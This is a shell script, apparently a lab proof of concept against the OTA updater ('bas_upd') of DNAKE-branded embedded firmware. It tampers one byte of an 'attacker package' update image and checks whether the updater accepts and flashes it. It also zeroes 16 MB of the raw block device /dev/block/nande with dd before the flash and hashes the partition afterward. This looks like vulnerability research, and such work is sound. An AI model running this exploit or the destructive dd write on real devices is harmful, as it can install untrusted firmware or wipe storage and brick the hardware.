export PATH=/tmp/shim:/var/bin:/dnake/bin:$PATH
export LD_LIBRARY_PATH=/dnake/lib:/system/lib
cd /dnake/data
log() { tr '\r' '\n' < /tmp/poc.out | grep -v "^$" | grep -v "Total\|Dload\|--:--"; }
mkdir -p /dnake/data/update /tmp/shim
printf '#!/bin/sh\necho "[lab] reboot intercepted: $*"\n' > /tmp/shim/reboot; chmod 755 /tmp/shim/reboot
rm -f /dnake/data/update/*
echo "== [B2] \$ bas_upd check   (attacker package, 1 byte of the version.json member changed at offset 420)"
cp /lab/poc-ota.img /dnake/data/update/poc-ota.img
printf '\101' | dd of=/dnake/data/update/poc-ota.img bs=1 seek=420 conv=notrunc 2>/dev/null
bas_upd check > /tmp/poc.out 2>&1; echo "[rc=$?]"; log | tail -6
rm -f /dnake/data/update/*
echo "== [U] \$ bas_upd upd-file /dnake/data/update/poc-ota.img   (attacker package, check + flash)"
cp /lab/poc-ota.img /dnake/data/update/poc-ota.img
dd if=/dev/zero of=/dev/block/nande bs=1048576 count=16 2>/dev/null
bas_upd upd-file /dnake/data/update/poc-ota.img > /tmp/poc.out 2>&1; echo "[rc=$?]"; log | tail -12
echo "== updater.log"; tail -12 /dnake/data/updater.log 2>&1
echo "== processes after:"; ps -o pid,comm | grep -E "desktop|monitor|dnake|upgrade|bas_upd"
echo "== nande sha256 (first 16.6 MB):"; dd if=/dev/block/nande bs=16600000 count=1 2>/dev/null | sha256sum
